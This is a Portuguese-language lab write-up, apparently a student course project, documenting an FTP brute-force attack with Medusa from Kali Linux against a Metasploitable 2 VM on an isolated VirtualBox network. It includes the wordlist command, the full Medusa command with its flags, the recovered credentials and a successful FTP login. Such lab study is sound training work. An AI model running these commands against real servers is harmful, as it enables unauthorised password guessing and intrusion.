# dio-lab-medusa-brute-force
Simulação de ataques de força bruta com Medusa e Kali Linux em ambiente controlado (VMs).
Consegui montar o ambiente de estudos no VirtualBox com uma rede Host-Only 192.168.56.0/24, Kali Linux 192.168.56.102 e Metasploitable 2 192.168.56.101
![Teste de conexão entre Kali e Metasploitable](images/images/ping-ambiente.png)
Cenário 1 — Força bruta em FTP com Medusa
Ambiente: Kali Linux 192.168.56.102 atacando o Metasploitable2
192.168.56.101, em rede Host-Only 192.168.56.0/24, no VirtualBox.
Teste feito somente neste laboratório próprio.
Serviço alvo: FTP na porta 21 — vsFTPd 2.3.4.
Wordlist usada
Lista pequena de teste, criada no Kali:
echo -e "msfadmin\npassword\n123456\nadmin" > /tmp/senhas.txt
Comando executado
medusa -h 192.168.56.101 -u msfadmin -P /tmp/senhas.txt -M ftp -n 21 -t 4 -f -v 6
-h 192.168.56.101: alvo
-u msfadmin: usuário testado
-P /tmp/senhas.txt: lista de senhas
-M ftp: módulo do serviço
-n 21: porta do FTP
-t 4: 4 tentativas em paralelo
-f: para ao encontrar a primeira senha válida
-v 6: nível de detalhe da saída
Resultado
2026-12-05 05:23:07 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
O Medusa encontrou a senha logo na primeira tentativa da lista
(1 de 4).
Validação do acesso
ftp 192.168.56.101
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:cassiano): msfadmin
331 Please specify the password.
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>
![Resultado do Medusa no FTP](images/images/ftp-medusa-result.png)
